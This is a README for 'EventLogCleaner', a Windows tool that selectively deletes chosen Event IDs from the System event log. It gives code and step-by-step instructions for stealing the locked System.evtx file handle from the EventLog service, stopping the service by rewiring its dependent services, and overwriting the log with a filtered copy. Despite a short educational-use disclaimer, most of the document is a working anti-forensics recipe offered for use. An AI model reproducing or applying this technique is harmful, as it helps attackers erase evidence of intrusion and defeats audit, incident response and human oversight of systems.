# EventLogCleaner

A Windows command-line tool that selectively removes events from the **System** event log (`System.evtx`) by Event ID. Built with native Win32 + `wevtapi` — no third-party dependencies.

## Disclaimer

**Educational and research purposes only.** This tool demonstrates how Windows event log storage works and how forensic traces can be selectively managed. Use it only on machines you own or are explicitly authorized to test. The authors do not condone illegal activity or unauthorized tampering with forensic evidence.

## Features

- Removes **one or more Event IDs** from the System log at once (space/comma separated)
- Does **not** clear the whole log — only the specified Event IDs are removed
- Snapshots and filters via the native `EvtExportLog` API for reliable, format-safe output
- Automatically handles the running EventLog service (stop → replace → start)
- Restores dependent service configurations after completion
- No permanent driver or service installation required

## How it works

1. **Privilege acquisition** — enables `SeDebugPrivilege` and `SeSecurityPrivilege` on the current token so the log file and service can be manipulated.

2. **Handle acquisition** — Windows keeps `System.evtx` locked while the EventLog service is running. The tool enumerates system handles (`NtQuerySystemInformation` → `SystemHandleInformation`), duplicates candidate handles with `NtDuplicateObject`, and matches the object name to the log file (`File` object type, name contains `system.evtx`). Non-blocking handles are filtered out by probing `NtQueryObject` on a worker thread.

3. **Snapshot** — the live file bytes are copied (via file mapping) into a temporary `.tmp` file in `%TEMP%`.

4. **Filter** — the snapshot is queried with `EvtExportLog` using an XPath filter:

   ```
   *[System[EventID != N]]
   ```

   with multiple IDs chained:

   ```
   *[System[EventID != N1 and EventID != N2 ...]]
   ```

   which produces a new, valid `.evtx` file containing every event **except** the targeted IDs.

5. **Service stop** — before overwriting, the tool enumerates active dependent services of `EventLog` and temporarily removes `EventLog` from their dependency lists (`ChangeServiceConfigW`), so the service can actually stop. It then stops the EventLog service.

6. **Replace** — the filtered file is written back over `C:\Windows\System32\winevt\Logs\System.evtx` and the log is truncated to the new size (`WriteFile` + `SetEndOfFile`).

7. **Restore** — the EventLog service is restarted and all original dependency strings are restored exactly as they were.

## Key APIs & code

### 1. Enumerate & steal a handle to the locked `System.evtx`

```cpp
// Enumerate every handle on the system
_NtQuerySystemInformation NtQuerySystemInformation =
    (_NtQuerySystemInformation)GetProcAddress(
        GetModuleHandleA("NtDll.dll"), "NtQuerySystemInformation");

status = NtQuerySystemInformation(
    SystemHandleInformation,      // 16
    handleInfo, handleInfoSize, NULL);

// Steal the file handle from another process
_NtDuplicateObject NtDuplicateObject =
    (_NtDuplicateObject)GetProcAddress(
        GetModuleHandleA("NtDll.dll"), "NtDuplicateObject");

NtDuplicateObject(processHandle, (HANDLE)handle.Handle,
    GetCurrentProcess(), &dupHandle, 0, 0, 0);

// Identify it as a File object, then read its name
_NtQueryObject NtQueryObject =
    (_NtQueryObject)GetProcAddress(
        GetModuleHandleA("NtDll.dll"), "NtQueryObject");

NtQueryObject(dupHandle, ObjectTypeInformation, objectTypeInfo, 0x1000, NULL); // -> "File"
NtQueryObject(dupHandle, ObjectNameInformation, objectNameInfo, 0x1000, NULL); // -> path

// Duplicate with full access into OUR process
DuplicateHandle(processHandle, (HANDLE)handle.Handle,
    GetCurrentProcess(), &newHandle, 0, 0, DUPLICATE_SAME_ACCESS);
```

### 2. Snapshot the live file via file mapping

```cpp
HANDLE hMapFile   = CreateFileMapping(hLive, NULL, PAGE_READONLY, 0, 0, NULL);
PVOID  pView      = MapViewOfFile(hMapFile, FILE_MAP_READ, 0, 0, 0);
memcpy(fileData.data(), pView, (size_t)fileSize.QuadPart);
UnmapViewOfFile(pView);
```

### 3. Rebuild the log without the target Event IDs (`wevtapi`)

```cpp
// XPath: "give me everything where System/EventID is NOT N"
std::wstring xpath = L"*[System[EventID != " +
                     std::to_wstring(eventIdToRemove) + L"]]";

// Export (write) the filtered log to a new file — this is the core API
BOOL ok = EvtExportLog(NULL,
    snapPath.c_str(),        // source .evtx (the snapshot)
    xpath.c_str(),           // XPath filter
    outPath.c_str(),         // destination .evtx
    EvtExportLogFilePath | EvtExportLogTolerateQueryErrors);
```

### 4. Free the file by stopping the EventLog service (SCM)

```cpp
OpenSCManager(...);                                   // connect to SCM
EnumDependentServicesW(hSvc, SERVICE_ACTIVE, ...);    // find dependents
QueryServiceConfigW(hDep, ...);                       // read their deps
ChangeServiceConfigW(hDep, ..., newDeps.data(), ...); // strip "EventLog" dep
ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);      // stop the service
```

### 5. Overwrite `System.evtx` and restore

```cpp
HANDLE hOrig = CreateFileW(logPath, GENERIC_WRITE, FILE_SHARE_READ,
                           NULL, OPEN_EXISTING, 0, NULL);
WriteFile(hOrig, resultData.data(), (DWORD)resultData.size(), &written, NULL);
SetEndOfFile(hOrig);       // truncate to the new (smaller) size
CloseHandle(hOrig);

StartServiceW(hSvc, 0, NULL);                        // restart EventLog
ChangeServiceConfigW(hDep, ..., origDeps.data(), ...); // put deps back
```

### API surface summary

| Purpose                    | API(s)                                                         |
|----------------------------|----------------------------------------------------------------|
| Enable privileges          | `OpenProcessToken`, `AdjustTokenPrivileges`, `LookupPrivilegeValueW` |
| Steal file handle          | `NtQuerySystemInformation`, `NtDuplicateObject`, `NtQueryObject`, `DuplicateHandle` |
| Snapshot log bytes         | `CreateFileMapping`, `MapViewOfFile`                           |
| Filter & rebuild `.evtx`   | `EvtExportLog` (with XPath `*[System[EventID != N]]`)          |
| Stop/start EventLog svc    | `OpenSCManager`, `ControlService`, `StartServiceW`, `EnumDependentServicesW` |
| Rewire service deps        | `QueryServiceConfigW`, `ChangeServiceConfigW`                  |
| Overwrite & truncate file  | `CreateFileW`, `WriteFile`, `SetEndOfFile`                     |

## License

MIT-style license. See the header of `main.cpp`.

Educational Use Only — use responsibly.